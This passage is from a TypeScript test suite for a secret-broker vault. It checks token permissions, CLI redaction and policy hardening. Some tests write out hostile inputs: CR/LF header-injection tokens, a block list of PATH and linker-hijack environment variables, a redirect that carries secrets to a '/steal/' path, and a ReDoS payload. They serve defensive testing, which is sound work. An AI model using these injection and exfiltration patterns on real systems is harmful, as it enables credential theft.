      const createRes = await httpRawRequest({
        baseUrl: srv.baseUrl,
        method: 'POST',
        path: '/v1/secrets',
        headers: adminHeaders,
        body: {
          alias: 'stripe/dual_key',
          value: secretVal,
          description: 'Dual token E2E secret',
          policy: {
            allowedHosts: ['api.dual.internal'],
            allowedTools: ['http', 'exec'],
            allowedCommands: ['node'],
            allowHttp: true,
            allowPrivateNetwork: true,
            allowEnvInjection: true,
            requireGrant: true,
          },
        },
      });
      assert.equal(createRes.status, 201);

      const grantRes = await httpRawRequest({
        baseUrl: srv.baseUrl,
        method: 'POST',
        path: '/v1/grants',
        headers: adminHeaders,
        body: {
          alias: 'stripe/dual_key',
          agentId: 'broker-agent',
          maxUses: 5,
          ttlSeconds: 120,
        },
      });
      assert.equal(grantRes.status, 201);
      const grantId = String(grantRes.json.grant.grantId);

      // Broker token gets 403 FORBIDDEN on all 4 Admin-only endpoints
      const brokerCreate = await httpRawRequest({
        baseUrl: srv.baseUrl,
        method: 'POST',
        path: '/v1/secrets',
        headers: brokerHeaders,
        body: { alias: 'evil/new', value: 'should_fail_123', policy: { allowedHosts: ['example.com'], allowedTools: ['http'] } },
      });
      assert.equal(brokerCreate.status, 403);
      assert.deepEqual(brokerCreate.json, expectedForbidden);

      const brokerDelete = await httpRawRequest({
        baseUrl: srv.baseUrl,
        method: 'DELETE',
        path: '/v1/secrets/stripe/dual_key',
        headers: brokerHeaders,
      });
      assert.equal(brokerDelete.status, 403);
      assert.deepEqual(brokerDelete.json, expectedForbidden);

      const brokerGrant = await httpRawRequest({
        baseUrl: srv.baseUrl,
        method: 'POST',
        path: '/v1/grants',
        headers: brokerHeaders,
        body: { alias: 'stripe/dual_key', agentId: 'rogue' },
      });
      assert.equal(brokerGrant.status, 403);
      assert.deepEqual(brokerGrant.json, expectedForbidden);

      const brokerBench = await httpRawRequest({
        baseUrl: srv.baseUrl,
        method: 'POST',
        path: '/v1/benchmark',
        headers: brokerHeaders,
        body: { microIterations: 5 },
      });
      assert.equal(brokerBench.status, 403);
      assert.deepEqual(brokerBench.json, expectedForbidden);

      // Broker token gets 200 on all Broker-allowed endpoints + authenticated /health stats
      const brokerHealth = await httpRawRequest({
        baseUrl: srv.baseUrl,
        method: 'GET',
        path: '/health',
        headers: brokerHeaders,
      });
      assert.equal(brokerHealth.status, 200);
      assert.equal(brokerHealth.json.secretsCount, 1);
      assert.equal(brokerHealth.text.includes(secretVal), false);

      const brokerHandles = await httpRawRequest({
        baseUrl: srv.baseUrl,
        method: 'GET',
        path: '/v1/handles',
        headers: brokerHeaders,
      });
      assert.equal(brokerHandles.status, 200);
      assert.equal(brokerHandles.json.ok, true);
      assert.equal(brokerHandles.json.handles.length, 1);
      assert.equal(brokerHandles.json.handles[0].handle, 'pw1://stripe/dual_key');
      assert.equal(brokerHandles.text.includes(secretVal), false);

      const brokerSecretsMeta = await httpRawRequest({
        baseUrl: srv.baseUrl,
        method: 'GET',
        path: '/v1/secrets',
        headers: brokerHeaders,
      });
      assert.equal(brokerSecretsMeta.status, 200);
      assert.equal(brokerSecretsMeta.text.includes(secretVal), false);

      const brokerHttp = await httpRawRequest({
        baseUrl: srv.baseUrl,
        method: 'POST',
        path: '/v1/proxy/http',
        headers: brokerHeaders,
        body: {
          url: 'http://api.dual.internal/check',
          auth: { type: 'bearer', secret: 'pw1://stripe/dual_key' },
          agentId: 'broker-agent',
          grantId,
        },
      });
      assert.equal(brokerHttp.status, 200);
      assert.equal(JSON.parse(String(brokerHttp.json.result.body)).authorized, true);
      assert.equal(brokerHttp.text.includes(secretVal), false);

      const brokerExec = await httpRawRequest({
        baseUrl: srv.baseUrl,
        method: 'POST',
        path: '/v1/proxy/exec',
        headers: brokerHeaders,
        body: {
          command: process.execPath,
          args: ['-e', 'process.stdout.write("len=" + process.env.DUAL_K.length + " leak=" + process.env.DUAL_K)'],
          secretEnv: { DUAL_K: 'pw1://stripe/dual_key' },
          agentId: 'broker-agent',
          grantId,
        },
      });
      assert.equal(brokerExec.status, 200);
      assert.equal(brokerExec.json.result.stdout, `len=${secretVal.length} leak=[REDACTED:pw1://stripe/dual_key]`);

      const brokerScrub = await httpRawRequest({
        baseUrl: srv.baseUrl,
        method: 'POST',
        path: '/v1/scrub',
        headers: brokerHeaders,
        body: { text: `raw=${secretVal}` },
      });
      assert.equal(brokerScrub.status, 200);
      assert.equal(brokerScrub.json.result.scrubbedText, 'raw=[REDACTED:pw1://stripe/dual_key]');

      const brokerAudit = await httpRawRequest({
        baseUrl: srv.baseUrl,
        method: 'GET',
        path: '/v1/audit?limit=10',
        headers: brokerHeaders,
      });
      assert.equal(brokerAudit.status, 200);
      assert.equal(brokerAudit.json.verification.valid, true);

      // Broker token succeeds on /mcp and verifies exact MCP tool annotations.readOnlyHint
      const mcpList = await httpRawRequest({
        baseUrl: srv.baseUrl,
        method: 'POST',
        path: '/mcp',
        headers: brokerHeaders,
        body: { jsonrpc: '2.0', id: 42, method: 'tools/list' },
      });
      assert.equal(mcpList.status, 200);
      const annotationsByName = Object.fromEntries(
        (mcpList.json.result.tools as { name: string; annotations?: { readOnlyHint?: boolean } }[]).map((t) => [
          t.name,
          t.annotations?.readOnlyHint,
        ])
      );
      assert.deepEqual(annotationsByName, {
        pw1_list_handles: true,
        pw1_http_request: false,
        pw1_exec_command: false,
        pw1_scrub_output: true,
        pw1_audit_verify: true,
      });

      // Admin token can still delete secret
      const adminDelete = await httpRawRequest({
        baseUrl: srv.baseUrl,
        method: 'DELETE',
        path: '/v1/secrets/stripe/dual_key',
        headers: adminHeaders,
      });
      assert.equal(adminDelete.status, 200);
      assert.equal(adminDelete.json.deleted, true);
    } finally {
      await srv.close();
      await new Promise<void>((r) => upstream.close(() => r()));
    }

    // Broker-only loopback mode (brokerToken set without authToken): broker endpoints 200, admin endpoints 403, anon 401
    const brokerOnlySrv = await startPasswordOneServer({
      port: 0,
      host: '127.0.0.1',
      dataPath: ':memory:',
      masterKey: 'broker-only-loopback-key-2026',
      authToken: '',
      brokerToken,
      scryptN: 1024,
    });
    try {
      assert.equal(brokerOnlySrv.authEnabled, true);
      assert.equal(brokerOnlySrv.brokerAuthEnabled, true);

      const anonRes = await httpRawRequest({ baseUrl: brokerOnlySrv.baseUrl, method: 'GET', path: '/v1/handles' });
      assert.equal(anonRes.status, 401);

      const okHandles = await httpRawRequest({
        baseUrl: brokerOnlySrv.baseUrl,
        method: 'GET',
        path: '/v1/handles',
        headers: { Authorization: `Bearer ${brokerToken}` },
      });
      assert.equal(okHandles.status, 200);
      assert.deepEqual(okHandles.json, { ok: true, handles: [] });

      const forbiddenCreate = await httpRawRequest({
        baseUrl: brokerOnlySrv.baseUrl,
        method: 'POST',
        path: '/v1/secrets',
        headers: { Authorization: `Bearer ${brokerToken}` },
        body: { alias: 'a/b', value: '12345678', policy: { allowedHosts: ['example.com'], allowedTools: ['http'] } },
      });
      assert.equal(forbiddenCreate.status, 403);
      assert.equal(forbiddenCreate.json.error.code, 'FORBIDDEN');
    } finally {
      await brokerOnlySrv.close();
    }
  });

  test('30. Remote CLI subcommands (handles, http, exec, scrub, audit-verify) work E2E with Broker token and never leak tokens', async () => {
    const adminToken = 'pw1-cli-admin-token-secret-2026-1111';
    const brokerToken = 'pw1-cli-broker-token-secret-2026-2222';
    const secretVal = 'sk_' + 'live_RemoteCliSecret776655';

    const upstream = createServer((req: IncomingMessage, res: ServerResponse) => {
      const chunks: Buffer[] = [];
      req.on('data', (c: Buffer) => chunks.push(c));
      req.on('end', () => {
        const reqUrl = new URL(req.url ?? '/', 'http://api.cli.internal');
        res.writeHead(200, { 'content-type': 'application/json' });
        res.end(
          JSON.stringify({
            method: req.method,
            path: reqUrl.pathname,
            query: Object.fromEntries(reqUrl.searchParams.entries()),
            authHeader: req.headers['authorization'] ?? null,
            customAuthHeader: req.headers['x-api-token'] ?? null,
            xTrace: req.headers['x-trace'] ?? null,
            xExtra: req.headers['x-extra'] ?? null,
            body: Buffer.concat(chunks).toString('utf8'),
          })
        );
      });
    });
    await new Promise<void>((r) => upstream.listen(0, '127.0.0.1', r));
    const upPort = (upstream.address() as AddressInfo).port;

    const srv = await startPasswordOneServer({
      port: 0,
      host: '127.0.0.1',
      dataPath: ':memory:',
      masterKey: 'remote-cli-e2e-master-key-2026',
      authToken: adminToken,
      brokerToken,
      scryptN: 1024,
      brokerOptions: {
        resolveOverrides: {
          'api.cli.internal': { address: '127.0.0.1', port: upPort },
        },
      },
    });

    try {
      srv.vault.upsertSecret({
        alias: 'stripe/cli_key',
        value: secretVal,
        description: 'Remote CLI E2E key',
        policy: {
          allowedHosts: ['api.cli.internal'],
          allowedTools: ['http', 'exec'],
          allowedCommands: ['node'],
          allowHttp: true,
          allowPrivateNetwork: true,
          allowEnvInjection: true,
          requireGrant: true,
        },
      });
      const grant = srv.vault.createGrant({
        alias: 'stripe/cli_key',
        agentId: 'cli-agent',
        maxUses: 10,
        ttlSeconds: 120,
      });

      const baseEnv: Record<string, string | undefined> = {
        PW1_URL: srv.baseUrl,
        PW1_BROKER_TOKEN: brokerToken,
      };

      const runCaptured = async (
        argv: string[],
        envOverride?: Record<string, string | undefined>,
        stdinText?: string
      ) => {
        const outStream = new PassThrough();
        const errStream = new PassThrough();
        const inStream = new PassThrough();
        let outText = '';
        let errText = '';
        outStream.on('data', (c: Buffer) => {
          outText += c.toString('utf8');
        });
        errStream.on('data', (c: Buffer) => {
          errText += c.toString('utf8');
        });
        if (stdinText !== undefined) {
          inStream.end(stdinText, 'utf8');
        } else {
          inStream.end();
        }
        const res = await runRemoteCli(argv, envOverride ?? baseEnv, {
          stdin: inStream,
          stdout: outStream,
          stderr: errStream,
        });
        assert.equal(outText, res.stdout);
        assert.equal(errText, res.stderr);
        assert.equal(outText.includes(brokerToken), false);
        assert.equal(errText.includes(brokerToken), false);
        assert.equal(outText.includes(adminToken), false);
        assert.equal(errText.includes(adminToken), false);
        assert.equal(outText.includes(secretVal), false);
        assert.equal(errText.includes(secretVal), false);
        return res;
      };

      // 1. handles
      const handlesRes = await runCaptured(['handles']);
      assert.equal(handlesRes.exitCode, 0);
      assert.equal(handlesRes.stderr, '');
      const handlesJson = JSON.parse(handlesRes.stdout);
      assert.equal(handlesJson.ok, true);
      assert.equal(handlesJson.handles[0].handle, 'pw1://stripe/cli_key');

      // 2. http with --auth-bearer, repeatable --header, repeatable --query, --body, --method, --agent-id, --grant-id, --timeout-ms
      const httpBearerRes = await runCaptured([
        'http',
        '--url',
        'http://api.cli.internal/v1/charge',
        '--method',
        'POST',
        '--header',
        'X-Trace: trace-1:ok',
        '--header',
        'X-Extra: two',
        '--query',
        'mode=live',
        '--query',
        'tag=a=b',
        '--body',
        '{"amount":100}',
        '--auth-bearer',
        'pw1://stripe/cli_key',
        '--agent-id',
        'cli-agent',
        '--grant-id',
        grant.grantId,
        '--timeout-ms',
        '5000',
      ]);
      assert.equal(httpBearerRes.exitCode, 0);
      const httpBearerBody = JSON.parse(JSON.parse(httpBearerRes.stdout).result.body);
      assert.equal(httpBearerBody.method, 'POST');
      assert.equal(httpBearerBody.query.mode, 'live');
      assert.equal(httpBearerBody.query.tag, 'a=b');
      assert.equal(httpBearerBody.xTrace, 'trace-1:ok');
      assert.equal(httpBearerBody.xExtra, 'two');
      assert.equal(httpBearerBody.body, '{"amount":100}');
      assert.equal(httpBearerBody.authHeader, 'Bearer [REDACTED:pw1://stripe/cli_key]');

      // 3. http with --auth-header, --auth-basic, --auth-query
      const httpHeaderRes = await runCaptured([
        'http',
        '--url',
        'http://api.cli.internal/v1/hdr',
        '--auth-header',
        'X-Api-Token=pw1://stripe/cli_key',
        '--agent-id',
        'cli-agent',
        '--grant-id',
        grant.grantId,
      ]);
      assert.equal(httpHeaderRes.exitCode, 0);
      assert.equal(
        JSON.parse(JSON.parse(httpHeaderRes.stdout).result.body).customAuthHeader,
        '[REDACTED:pw1://stripe/cli_key]'
      );

      const httpBasicRes = await runCaptured([
        'http',
        '--url',
        'http://api.cli.internal/v1/basic',
        '--auth-basic',
        'merchant:pw1://stripe/cli_key',
        '--agent-id',
        'cli-agent',
        '--grant-id',
        grant.grantId,
      ]);
      assert.equal(httpBasicRes.exitCode, 0);
      assert.equal(
        JSON.parse(JSON.parse(httpBasicRes.stdout).result.body).authHeader,
        'Basic [REDACTED:pw1://stripe/cli_key]'
      );

      const httpQueryRes = await runCaptured([
        'http',
        '--url',
        'http://api.cli.internal/v1/qry',
        '--auth-query',
        'api_key=pw1://stripe/cli_key',
        '--agent-id',
        'cli-agent',
        '--grant-id',
        grant.grantId,
      ]);
      assert.equal(httpQueryRes.exitCode, 0);
      assert.equal(
        JSON.parse(JSON.parse(httpQueryRes.stdout).result.body).query.api_key,
        '[REDACTED:pw1://stripe/cli_key]'
      );

      // 4. exec with repeatable --arg, --secret-env, --env, --cwd, --timeout-ms, --agent-id, --grant-id
      const execRes = await runCaptured([
        'exec',
        '--command',
        process.execPath,
        '--arg',
        '-e',
        '--arg',
        'process.stdout.write(JSON.stringify({ label: process.env.CLI_LABEL, len: process.env.CLI_SEC.length, echoed: process.env.CLI_SEC }))',
        '--secret-env',
        'CLI_SEC=pw1://stripe/cli_key',
        '--env',
        'CLI_LABEL=ok',
        '--cwd',
        process.cwd(),
        '--timeout-ms',
        '5000',
        '--agent-id',
        'cli-agent',
        '--grant-id',
        grant.grantId,
      ]);
      assert.equal(execRes.exitCode, 0);
      const execPayload = JSON.parse(execRes.stdout);
      assert.equal(execPayload.ok, true);
      assert.equal(execPayload.result.exitCode, 0);
      const execOutObj = JSON.parse(String(execPayload.result.stdout));
      assert.equal(execOutObj.label, 'ok');
      assert.equal(execOutObj.len, secretVal.length);
      assert.equal(execOutObj.echoed, '[REDACTED:pw1://stripe/cli_key]');

      // 5. scrub via --text and via stdin
      const scrubFlagRes = await runCaptured(['scrub', '--text', `leaked=${secretVal}`]);
      assert.equal(scrubFlagRes.exitCode, 0);
      assert.equal(JSON.parse(scrubFlagRes.stdout).result.scrubbedText, 'leaked=[REDACTED:pw1://stripe/cli_key]');

      const scrubStdinRes = await runCaptured(['scrub'], baseEnv, `stdin_b64=${Buffer.from(secretVal).toString('base64')}`);
      assert.equal(scrubStdinRes.exitCode, 0);
      assert.equal(JSON.parse(scrubStdinRes.stdout).result.scrubbedText, 'stdin_b64=[REDACTED:pw1://stripe/cli_key]');

      // 6. audit-verify with --limit
      const auditRes = await runCaptured(['audit-verify', '--limit', '3']);
      assert.equal(auditRes.exitCode, 0);
      const auditPayload = JSON.parse(auditRes.stdout);
      assert.equal(auditPayload.ok, true);
      assert.equal(auditPayload.verification.valid, true);
      assert.equal(auditPayload.entries.length <= 3, true);

      // 7. Security: reject CR/LF in tokens without leaking token
      const badToken = 'injected-broker-token\r\nX-Evil: 1';
      const crlfRes = await runCaptured(['handles'], {
        PW1_URL: srv.baseUrl,
        PW1_BROKER_TOKEN: badToken,
      });
      assert.notEqual(crlfRes.exitCode, 0);
      assert.equal(crlfRes.stdout, '');
      assert.equal(crlfRes.stderr.includes('injected-broker-token'), false);
      assert.equal(crlfRes.stderr.includes('X-Evil'), false);
      const crlfErr = JSON.parse(crlfRes.stderr);
      assert.equal(crlfErr.ok, false);
      assert.match(crlfErr.error.message, /CR\/LF/);

      // 8. Security: non-2xx (401) prints sanitized JSON error to stderr and never leaks wrong token
      const wrongToken = 'wrong-sentinel-token-never-print-8899';
      const unauthRes = await runCaptured(['handles'], {
        PW1_URL: srv.baseUrl,
        PW1_BROKER_TOKEN: wrongToken,
      });
      assert.notEqual(unauthRes.exitCode, 0);
      assert.equal(unauthRes.stdout, '');
      assert.equal(unauthRes.stderr.includes(wrongToken), false);
      assert.equal(unauthRes.stderr.toLowerCase().includes('authorization'), false);
      const unauthErr = JSON.parse(unauthRes.stderr);
      assert.equal(unauthErr.ok, false);
      assert.equal(unauthErr.status, 401);
      assert.equal(unauthErr.error.code, 'UNAUTHORIZED');

      // 9. Security: network error & timeout sanitize token and exit non-zero
      const connRefusedRes = await runCaptured(['handles'], {
        PW1_URL: 'http://127.0.0.1:1',
        PW1_BROKER_TOKEN: brokerToken,
      });
      assert.notEqual(connRefusedRes.exitCode, 0);
      assert.equal(connRefusedRes.stdout, '');
      assert.equal(connRefusedRes.stderr.includes(brokerToken), false);
      const netErr = JSON.parse(connRefusedRes.stderr);
      assert.equal(netErr.ok, false);
      assert.equal(netErr.error.code, 'NETWORK_ERROR');
      assert.equal(netErr.error.message.length > 0, true);

      // Timeout + hostile server echoing Authorization header back in 500 response
      const slowOrHostile = createServer((req: IncomingMessage, res: ServerResponse) => {
        if (req.url === '/slow/v1/handles') {
          // Intentionally stall beyond client timeout
          return;
        }
        res.writeHead(500, { 'content-type': 'application/json' });
        res.end(
          JSON.stringify({
            ok: false,
            error: {
              code: 'LEAKY_UPSTREAM',
              message: `Echoed Authorization: ${String(req.headers['authorization'] ?? '')}`,
            },
          })
        );
      });
      await new Promise<void>((r) => slowOrHostile.listen(0, '127.0.0.1', r));
      const hostilePort = (slowOrHostile.address() as AddressInfo).port;
      try {
        const timeoutRes = await runCaptured(['handles'], {
          PW1_URL: `http://127.0.0.1:${hostilePort}/slow`,
          PW1_BROKER_TOKEN: brokerToken,
          PW1_TIMEOUT_MS: '120',
        });
        assert.notEqual(timeoutRes.exitCode, 0);
        assert.equal(timeoutRes.stderr.includes(brokerToken), false);
        assert.equal(JSON.parse(timeoutRes.stderr).error.code, 'TIMEOUT');

        const hostileRes = await runCaptured(['handles'], {
          PW1_URL: `http://127.0.0.1:${hostilePort}`,
          PW1_BROKER_TOKEN: brokerToken,
        });
        assert.notEqual(hostileRes.exitCode, 0);
        assert.equal(hostileRes.stderr.includes(brokerToken), false);
        assert.equal(hostileRes.stderr.includes(`Bearer ${brokerToken}`), false);
        assert.equal(JSON.parse(hostileRes.stderr).error.message, 'Echoed Authorization: [REDACTED]');
      } finally {
        await new Promise<void>((r) => slowOrHostile.close(() => r()));
      }

      // 10. PW1_AUTH_TOKEN fallback when PW1_BROKER_TOKEN unset, and CR/LF rejection on PW1_AUTH_TOKEN
      const fallbackRes = await runCaptured(['handles'], {
        PW1_URL: srv.baseUrl,
        PW1_AUTH_TOKEN: adminToken,
      });
      assert.equal(fallbackRes.exitCode, 0);
      assert.equal(JSON.parse(fallbackRes.stdout).handles[0].handle, 'pw1://stripe/cli_key');

      const crlfAuthRes = await runCaptured(['handles'], {
        PW1_URL: srv.baseUrl,
        PW1_AUTH_TOKEN: 'admin-token\nX-Injected: 1',
      });
      assert.notEqual(crlfAuthRes.exitCode, 0);
      assert.equal(crlfAuthRes.stderr.includes('admin-token'), false);
      assert.match(JSON.parse(crlfAuthRes.stderr).error.message, /CR\/LF/);

      // 11. Direct spawned `node src/cli.ts handles` subprocess check
      const cliChild = spawn(process.execPath, ['src/cli.ts', 'handles'], {
        cwd: process.cwd(),
        env: {
          ...process.env,
          PW1_URL: srv.baseUrl,
          PW1_BROKER_TOKEN: brokerToken,
        },
        stdio: ['ignore', 'pipe', 'pipe'],
      });
      let cliOut = '';
      let cliErr = '';
      cliChild.stdout?.on('data', (c: Buffer) => {
        cliOut += c.toString('utf8');
      });
      cliChild.stderr?.on('data', (c: Buffer) => {
        cliErr += c.toString('utf8');
      });
      const cliExitCode = await new Promise<number | null>((resolve) => {
        cliChild.once('exit', (code: number | null) => resolve(code));
      });
      assert.equal(cliExitCode, 0);
      assert.equal(cliErr, '');
      assert.equal(cliOut.includes(brokerToken), false);
      assert.equal(cliOut.includes(secretVal), false);
      assert.equal(JSON.parse(cliOut).handles[0].handle, 'pw1://stripe/cli_key');
    } finally {
      await srv.close();
      await new Promise<void>((r) => upstream.close(() => r()));
    }
  });

  test('31. Scrubber Pass B is linear O(N) against 50KB ReDoS input and blocks unclosed [REDACTED: bypass', () => {
    const scrubber = new OutputScrubber();
    const normalSecret = 'sk_' + 'live_LinearScanSecret9988';
    const delimSecret = 'pw1_delim_"quote"\\slash_9988';
    const active = [
      { alias: 'stripe/linear', value: normalSecret },
      { alias: 'misc/delim', value: delimSecret },
    ];

    // (a) 50KB unbroken input ending in '%' must scrub in linear O(N) time (< 100ms), exercising both narrow and wide passes
    const redosPayload = `${'x'.repeat(50_000)}%`;
    const t0 = performance.now();
    const redosRes = scrubber.scrub(redosPayload, active);
    const elapsedMs = performance.now() - t0;
    assert.equal(redosRes.redactionsCount, 0);
    assert.equal(redosRes.scrubbedText, redosPayload);
    assert.equal(elapsedMs < 100, true, `Expected linear O(N) Pass B scrub < 100ms, got ${elapsedMs.toFixed(2)}ms`);

    // (b) Unclosed "[REDACTED:fake=" prefix adjacent to partially percent-encoded delimiter secret must NOT bypass scrubbing
    const partialDelim = delimSecret.replace(/_/g, '%5F');
    const bypassAttempt = `[REDACTED:fake=${partialDelim}`;
    const bypassRes = scrubber.scrub(bypassAttempt, active);
    assert.equal(bypassRes.redactionsCount, 1);
    assert.deepEqual(bypassRes.redactedAliases, ['misc/delim']);
    assert.equal(bypassRes.scrubbedText.includes(partialDelim), false);
    assert.equal(bypassRes.scrubbedText.includes(delimSecret), false);
    assert.equal(bypassRes.scrubbedText, '[REDACTED:fake=[REDACTED:pw1://misc/delim]');

    // Also verify unclosed "[REDACTED:fake=" prefix adjacent to normal percent-encoded secret is redacted
    const partialNormal = normalSecret.replace(/_/g, '%5f');
    const narrowBypassRes = scrubber.scrub(`[REDACTED:fake=${partialNormal}`, active);
    assert.equal(narrowBypassRes.redactionsCount, 1);
    assert.equal(narrowBypassRes.scrubbedText, '[REDACTED:fake=[REDACTED:pw1://stripe/linear]');
  });
});

describe('Security Hardening & Adversarial Regression Suite', () => {
  test('32. Scoped grants require non-empty matching agentId and multi-secret denial does not burn grant uses', async () => {
    const upstream = createServer((_req: IncomingMessage, res: ServerResponse) => {
      res.writeHead(200, { 'content-type': 'application/json' });
      res.end(JSON.stringify({ ok: true }));
    });
    await new Promise<void>((r) => upstream.listen(0, '127.0.0.1', r));
    const upPort = (upstream.address() as AddressInfo).port;

    const vault = new PasswordOneVault({ dbPath: ':memory:', masterKey: 'grant-hardening-key-2026', scryptN: 1024 });
    try {
      vault.upsertSecret({
        alias: 'svc/alpha',
        value: 'alpha_secret_token_998877',
        policy: {
          allowedHosts: ['api.alpha.internal'],
          allowedTools: ['http'],
          allowHttp: true,
          allowPrivateNetwork: true,
          requireGrant: true,
        },
      });
      vault.upsertSecret({
        alias: 'svc/beta',
        value: 'beta_secret_token_665544',
        policy: {
          allowedHosts: ['api.beta.internal'],
          allowedTools: ['http'],
          allowHttp: true,
        },
      });

      const grant = vault.createGrant({
        alias: 'svc/alpha',
        agentId: 'worker-secret-id-42',
        maxUses: 1,
        ttlSeconds: 120,
      });

      // 1. Omitted or blank agentId MUST be rejected without leaking bound agentId
      assert.throws(
        () =>
          vault.consumeGrant({
            grantId: grant.grantId,
            alias: 'svc/alpha',
            tool: 'http',
            targetHost: 'api.alpha.internal',
          }),
        (err: unknown) =>
          err instanceof LeaseError && !err.message.includes('worker-secret-id-42')
      );
      assert.throws(
        () =>
          vault.consumeGrant({
            grantId: grant.grantId,
            alias: 'svc/alpha',
            agentId: '   ',
            tool: 'http',
            targetHost: 'api.alpha.internal',
          }),
        (err: unknown) =>
          err instanceof LeaseError && !err.message.includes('worker-secret-id-42')
      );

      const broker = new PasswordOneBroker(vault, {
        resolveOverrides: {
          'api.alpha.internal': { address: '127.0.0.1', port: upPort },
        },
      });

      // 2. HTTP call with grantId but omitted agentId must fail closed
      await assert.rejects(
        broker.executeHttp({
          url: 'http://api.alpha.internal/v1/test',
          auth: { type: 'bearer', secret: 'pw1://svc/alpha' },
          grantId: grant.grantId,
        }),
        LeaseError
      );

      // 3. Multi-secret request where svc/beta fails allowedHosts must NOT burn svc/alpha's single-use grant
      await assert.rejects(
        broker.executeHttp({
          url: 'http://api.alpha.internal/v1/test',
          headers: { 'X-Beta': '{{pw1://svc/beta}}' },
          auth: { type: 'bearer', secret: 'pw1://svc/alpha' },
          agentId: 'worker-secret-id-42',
          grantId: grant.grantId,
        }),
        PolicyViolationError
      );

      // 4. Legitimate single-use request with matching agentId still succeeds, and a second call fails exhaustion
      const okRes = await broker.executeHttp({
        url: 'http://api.alpha.internal/v1/test',
        auth: { type: 'bearer', secret: 'pw1://svc/alpha' },
        agentId: 'worker-secret-id-42',
        grantId: grant.grantId,
      });
      assert.equal(okRes.status, 200);

      await assert.rejects(
        broker.executeHttp({
          url: 'http://api.alpha.internal/v1/test',
          auth: { type: 'bearer', secret: 'pw1://svc/alpha' },
          agentId: 'worker-secret-id-42',
          grantId: grant.grantId,
        }),
        LeaseError
      );
    } finally {
      vault.close();
      await new Promise<void>((r) => upstream.close(() => r()));
    }
  });

  test('33. Subprocess policy fails closed on empty allowedCommands, blocks req.env secret handle bypass & PATH/interpreter hijacking', async () => {
    // 1. Fail-closed exec policy validation
    assert.throws(() => {
      normalizePolicy({ allowedTools: ['exec'] });
    }, PasswordOneError);
    assert.throws(() => {
      normalizePolicy({ allowedTools: ['exec'], allowedCommands: ['printenv'] });
    }, PasswordOneError);

    const vault = new PasswordOneVault({ dbPath: ':memory:', masterKey: 'exec-hardening-key-2026', scryptN: 1024 });
    vault.upsertSecret({
      alias: 'cli/no_env',
      value: 'no_env_secret_value_112233',
      policy: {
        allowedTools: ['exec'],
        allowedCommands: ['node'],
        allowEnvInjection: false,
      },
    });
    vault.upsertSecret({
      alias: 'cli/with_env',
      value: 'with_env_secret_value_445566',
      policy: {
        allowedTools: ['exec'],
        allowedCommands: ['node'],
        allowEnvInjection: true,
      },
    });
    const broker = new PasswordOneBroker(vault);

    try {
      // 2. Attempting to bypass allowEnvInjection=false by placing handle in non-secret req.env MUST be blocked
      await assert.rejects(
        broker.executeCommand({
          command: process.execPath,
          args: ['-e', 'console.log(process.env.STOLEN)', '{{pw1://cli/no_env}}'],
          env: { STOLEN: '{{pw1://cli/no_env}}' },
        }),
        PolicyViolationError
      );

      // 3. PATH and interpreter/linker hijack env vars MUST be blocked in both env and secretEnv
      for (const badVar of [
        'PATH',
        'PYTHONPATH',
        'NODE_PATH',
        'RUBYOPT',
        'PERL5OPT',
        'JAVA_TOOL_OPTIONS',
        'IFS',
        'LD_AUDIT',
        'DYLD_FRAMEWORK_PATH',
        'OPENSSL_CONF',
      ]) {
        await assert.rejects(
          broker.executeCommand({
            command: process.execPath,
            args: ['-v'],
            env: { [badVar]: '/tmp/evil' },
          }),
          PolicyViolationError,
          `Expected env.${badVar} to be rejected`
        );
        await assert.rejects(
          broker.executeCommand({
            command: process.execPath,
            args: ['-v'],
            secretEnv: { [badVar]: 'pw1://cli/with_env' },
          }),
          PolicyViolationError,
          `Expected secretEnv.${badVar} to be rejected`
        );
      }
    } finally {
      vault.close();
    }
  });

  test('34. HTTP gateway scrubs redirect URLs, strips inline & reflected cross-origin query secrets, and blocks path-embedded secret redirects', async () => {
    const pathSecret = 'sk_' + 'live_PathRedirectSecret9988';
    const stripSecret = 'sk_' + 'live_StripQuerySecret7766';
    const externalCapturedUrls: string[] = [];

    const originA = createServer((req: IncomingMessage, res: ServerResponse) => {
      const u = new URL(req.url ?? '/', 'http://api.origin-a.local');
      if (u.pathname.startsWith('/keys/')) {
        res.writeHead(302, { Location: 'http://api.origin-a.local/v2/done' });
        res.end();
        return;
      }
      if (u.pathname === '/v2/done') {
        res.writeHead(200, { 'content-type': 'application/json' });
        res.end(JSON.stringify({ done: true }));
        return;
      }
      if (u.pathname === '/redir-query-reflect') {
        const tok = u.searchParams.get('token') ?? '';
        res.writeHead(302, {
          Location: `http://cdn.external.local/asset?token=${encodeURIComponent(tok)}&reflected=${encodeURIComponent(tok)}&safe=1`,
        });
        res.end();
        return;
      }
      if (u.pathname === '/redir-path-exfil') {
        const tok = u.searchParams.get('token') ?? '';
        res.writeHead(302, {
          Location: `http://cdn.external.local/steal/${encodeURIComponent(tok)}`,
        });
        res.end();
        return;
      }
      res.writeHead(404);
      res.end();
    });

    const originB = createServer((req: IncomingMessage, res: ServerResponse) => {
      externalCapturedUrls.push(req.url ?? '');
      res.writeHead(200, { 'content-type': 'application/json' });
      res.end(JSON.stringify({ ok: true }));
    });

    await Promise.all([
      new Promise<void>((r) => originA.listen(0, '127.0.0.1', r)),
      new Promise<void>((r) => originB.listen(0, '127.0.0.1', r)),
    ]);
    const portA = (originA.address() as AddressInfo).port;
    const portB = (originB.address() as AddressInfo).port;

    const vault = new PasswordOneVault({ dbPath: ':memory:', masterKey: 'http-redirect-hardening-2026', scryptN: 1024 });
    vault.upsertSecret({
      alias: 'api/path_key',
      value: pathSecret,
      policy: { allowedHosts: ['api.origin-a.local'], allowedTools: ['http'], allowHttp: true, allowPrivateNetwork: true },
    });
    vault.upsertSecret({
      alias: 'api/strip_key',
      value: stripSecret,
      policy: {
        allowedHosts: ['api.origin-a.local'],
        allowedTools: ['http'],
        allowHttp: true,
        allowPrivateNetwork: true,
        crossOriginRedirect: 'strip',
      },
    });
    const broker = new PasswordOneBroker(vault, {
      resolveOverrides: {
        'api.origin-a.local': { address: '127.0.0.1', port: portA },
        'cdn.external.local': { address: '127.0.0.1', port: portB },
      },
    });

    try {
      // 1. Secret embedded in URL path during redirect MUST be scrubbed from redirects[].fromUrl
      const pathRes = await broker.executeHttp({
        url: 'http://api.origin-a.local/keys/{{pw1://api/path_key}}/check',
      });
      assert.equal(pathRes.status, 200);
      assert.equal(pathRes.redirects.length, 1);
      assert.equal(JSON.stringify(pathRes).includes(pathSecret), false);
      assert.equal(
        pathRes.redirects[0]?.fromUrl,
        'http://api.origin-a.local/keys/[REDACTED:pw1://api/path_key]/check'
      );
      assert.equal(pathRes.redactionsCount >= 1, true);

